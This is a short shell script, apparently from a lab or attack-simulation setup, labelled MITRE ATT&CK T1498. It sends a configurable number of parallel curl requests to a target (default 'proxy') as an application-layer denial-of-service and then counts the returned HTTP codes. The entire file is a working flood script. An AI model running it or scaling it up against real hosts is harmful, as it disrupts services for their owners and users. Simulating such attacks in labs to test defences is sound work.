#!/bin/sh
# MITRE ATT&CK: T1498 - Network Denial of Service
TARGET="${TARGET:-proxy}"
REQUESTS="${REQUESTS:-200}"
CONCURRENCY="${CONCURRENCY:-20}"

echo "[*] DDoS applicatif sur http://$TARGET/ ($REQUESTS requêtes, $CONCURRENCY en parallèle)"
seq 1 "$REQUESTS" | xargs -P "$CONCURRENCY" -I{} curl -s -o /dev/null -w "%{http_code}\n" "http://$TARGET/" > /tmp/ddos_results.txt
echo "[*] Résumé des codes HTTP reçus :"
sort /tmp/ddos_results.txt | uniq -c